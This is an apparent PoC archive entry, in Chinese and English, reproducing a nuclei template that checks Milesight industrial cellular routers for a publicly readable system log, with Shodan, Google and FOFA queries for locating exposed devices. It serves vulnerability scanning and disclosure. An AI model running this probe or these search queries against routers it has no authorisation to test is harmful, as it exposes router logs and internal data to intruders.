---
title: 'milesight-system-log: Milesight Industrial Cellular Routers - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: milesight
product: Milesight
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/milesight-system-log.yaml
biupoc_url: https://poc.biu.life/ti/9B1cn5_VBGbKvOR8NJcuKcZzYM20pIyKwzRuJBFN7DW0vrTYJGFxM11rXzEHjMOGeXe4S1_2He5TR61RzTWnR9sgXn6QI6xO8g4B3KwCTgEu4IaxVm7flRs2teVM6LHRlno
references:
- https://pentest-tools.com/vulnerabilities-exploits/milesight-routers-information-disclosure_2865
- https://www.sentinelone.com/vulnerability-database/cve-2023-43261/
- https://thehackernews.com/2025/10/hackers-exploit-milesight-routers-to.html
- https://vulncheck.com/blog/real-world-cve-2023-43261
- https://talosintelligence.com/vulnerability_reports/TALOS-2023-1694
- https://s4e.io/tools/milesight-industrial-cellular-routers-exposure-scanner
- https://www.securityweek.com/milesight-industrial-router-vulnerability-possibly-exploited-in-attacks/
- https://www.exploit-db.com/exploits/51784
- https://nquiringminds.com/cybernews/severe-security-vulnerabilities-found-in-milesight-routers-and-south-river-technologies-servers/
- https://thehackernews.com/2023/10/experts-warn-of-severe-flaws-affecting.html
- https://github.com/win3zz/CVE-2023-43261
- https://www.cvedetails.com/cve/CVE-2023-43261/
- https://dbugs.ptsecurity.com/vulnerability/PT-2023-5865
---

# milesight-system-log: Milesight Industrial Cellular Routers - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9B1cn5_VBGbKvOR8NJcuKcZzYM20pIyKwzRuJBFN7DW0vrTYJGFxM11rXzEHjMOGeXe4S1_2He5TR61RzTWnR9sgXn6QI6xO8g4B3KwCTgEu4IaxVm7flRs2teVM6LHRlno) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Milesight
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A critical security vulnerability has been identified in Milesight Industrial Cellular Routers, compromising the security discovered that it was publicly disclosing system logs, which included internal information.

## PoC

```yaml
id: milesight-system-log

info:
  name: Milesight Industrial Cellular Routers - Information Disclosure
  author: ritikchaddha
  severity: high
  description: |
    A critical security vulnerability has been identified in Milesight Industrial Cellular Routers, compromising the security discovered that it was publicly disclosing system logs, which included internal information.
  reference:
    - https://medium.com/@win3zz/inside-the-router-how-i-accessed-industrial-routers-and-reported-the-flaws-29c34213dfdf
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.html:rt_title
    google-query: '"/lang/log/system" ext:log'
    product: ur5x_firmware
    vendor: milesight
    fofa-query: body=rt_title
  tags: milesight,log,exposure,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/lang/log/system.log'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'daemon.info'
          - 'authpriv.info'
        condition: and

      - type: word
        part: header
        words:
          - 'text/plain'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205cecd3b13503059874313d7a1302e00bd21d57c67758ac784c1263e75ff5602e022100d53dc75f75c04d292d36a16e1388620f1adcbffacfa0593a459bd51039d4d4fb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_milesight-system-log-milesight-industrial-cellular-routers-information-disclosure.yaml`](../../pocs/2025/2025_milesight-system-log-milesight-industrial-cellular-routers-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/logs/milesight-system-log.yaml
- https://pentest-tools.com/vulnerabilities-exploits/milesight-routers-information-disclosure_2865
- https://www.sentinelone.com/vulnerability-database/cve-2023-43261/
- https://thehackernews.com/2025/10/hackers-exploit-milesight-routers-to.html
- https://vulncheck.com/blog/real-world-cve-2023-43261
- https://talosintelligence.com/vulnerability_reports/TALOS-2023-1694
- https://s4e.io/tools/milesight-industrial-cellular-routers-exposure-scanner
- https://www.securityweek.com/milesight-industrial-router-vulnerability-possibly-exploited-in-attacks/
- https://www.exploit-db.com/exploits/51784
- https://nquiringminds.com/cybernews/severe-security-vulnerabilities-found-in-milesight-routers-and-south-river-technologies-servers/
- https://thehackernews.com/2023/10/experts-warn-of-severe-flaws-affecting.html
- https://github.com/win3zz/CVE-2023-43261
- https://www.cvedetails.com/cve/CVE-2023-43261/
- https://dbugs.ptsecurity.com/vulnerability/PT-2023-5865
